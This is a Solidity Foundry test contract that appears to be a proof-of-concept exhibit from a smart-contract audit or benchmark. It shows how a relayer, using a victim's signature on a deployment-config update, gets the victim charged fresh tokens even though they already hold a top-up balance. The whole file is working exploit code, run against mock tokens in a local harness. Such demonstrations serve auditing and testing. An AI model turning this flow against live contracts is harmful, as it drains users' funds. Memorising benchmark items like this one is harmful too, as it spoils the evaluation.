// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_212_L08_r1 is ExhibitHarness {
    uint256 constant PK = 0xA11CE;
    uint256 constant COST = 100e18;
    uint256 constant TOPUP = 100e18;

    address signer;
    address relayer;
    bytes32 requestID;

    function _setupPayment() private {
        signer = vm.addr(PK);
        relayer = address(0xBEEF);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _createAndPickup() private {
        vm.prank(signer);
        requestID = blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "url", address(mockToken)
        );
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, requestID);
    }

    function _topUpAndSign() private returns (bytes memory sig) {
        mockToken.mint(signer, TOPUP + COST);
        vm.startPrank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(mockToken), TOPUP);
        vm.stopPrank();

        string memory updatedConfig = "updated-config";
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId, updatedConfig, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment();
        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));

        _createAndPickup();
        bytes memory sig = _topUpAndSign();

        uint256 balBefore = mockToken.balanceOf(signer);
        uint256 topUpBefore = blueprint.userTopUpMp(signer, address(mockToken));

        vm.prank(relayer);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, "updated-config", sig
        );

        uint256 balAfter = mockToken.balanceOf(signer);
        assertEq(balAfter, balBefore - COST, "signer charged fresh tokens despite top-up");
        assertEq(
            blueprint.userTopUpMp(signer, address(mockToken)),
            topUpBefore,
            "top-up balance was not consumed"
        );
    }
}
